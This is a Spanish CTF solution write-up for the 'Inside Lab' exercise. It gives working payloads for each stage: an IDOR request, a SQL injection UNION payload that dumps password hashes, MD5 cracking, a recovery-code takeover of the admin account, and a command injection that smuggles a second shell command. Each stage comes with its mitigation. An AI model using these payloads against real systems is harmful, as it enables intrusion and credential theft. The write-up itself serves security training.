# Solución y Mitigación — Inside Lab CTF

## Recorrido completo

1. **Inicio de sesión inicial**:
   - Credenciales: `analista@intranet.local` / `Analista2026!` (en `/login.html` o `POST /api/login.php` con token CSRF de `GET /api/csrf.php`).
2. **Etapa 1 — IDOR (`GET /api/reportes.php?id=4`)**:
   - Se accede al reporte reservado `INC-2026-04`.
   - Evidencia: `rafael@intranet.local` registró sesión en `TERM-04` el `2026-11-14 02:18:00`, contradiciendo su turno diurno (`08:00-16:00` en `TERM-02`) y su salida de planta (`16:05`). Además se obtiene `REF-REC-9042`.
   - **Mitigación (en `main`)**: validar `es_reservado` y propiedad del recurso en `ReporteRepository` según el rol del usuario autenticado.
3. **Etapa 2 — SQL Injection (`GET /api/reportes.php?buscar=...`)**:
   - Payload: `%') UNION SELECT id, correo, clave, rol, es_legacy FROM usuarios -- `
   - Se obtiene el hash MD5 de `soporte@intranet.local`: `b73eae5d66accc5b54b260fab09e4831`.
   - **Mitigación (en `main`)**: usar exclusivamente sentencias preparadas (`PDO::prepare` + `execute`).
4. **Etapa 3 — Hash débil**:
   - `b73eae5d66accc5b54b260fab09e4831` = `md5("Soporte2024!")`.
   - Iniciar sesión como `soporte@intranet.local` / `Soporte2024!`.
   - **Mitigación**: usar `password_hash(..., PASSWORD_BCRYPT)` o Argon2id para todas las cuentas sin excepciones heredadas.
5. **Etapa 4 — Escalada vía recuperación (`POST /api/recuperar.php`)**:
   - Enviar `{"usuario_id": 4, "codigo_recuperacion": "REF-REC-9042", "nueva_clave": "NuevaAdmin2026!"}` con token CSRF.
   - Iniciar sesión como `admin@intranet.local` / `NuevaAdmin2026!`.
   - **Mitigación**: vincular el token de recuperación al usuario autenticado/correo verificado, usar tokens aleatorios de un solo uso y expiración.
6. **Etapa 5 — Command Injection (`POST /api/admin.php`)**:
   - Enviar `{"accion": "diagnostico", "host": "127.0.0.1; cat /var/lib/inside_lab/evidencia_final.txt"}`.
   - Se obtiene `FLAG{inside_lab_audit_trail_verified_2026}`.
   - **Mitigación**: evitar `shell_exec()` o validar estrictamente el formato (IP/hostname) y usar `escapeshellarg()`.
7. **Etapa 6 — Contraste de auditoría**:
   - Leer `/var/lib/inside_lab_audit/auditoria_inmutable.log` (`root:root`, `0444`), protegido frente a modificaciones de `www-data`.
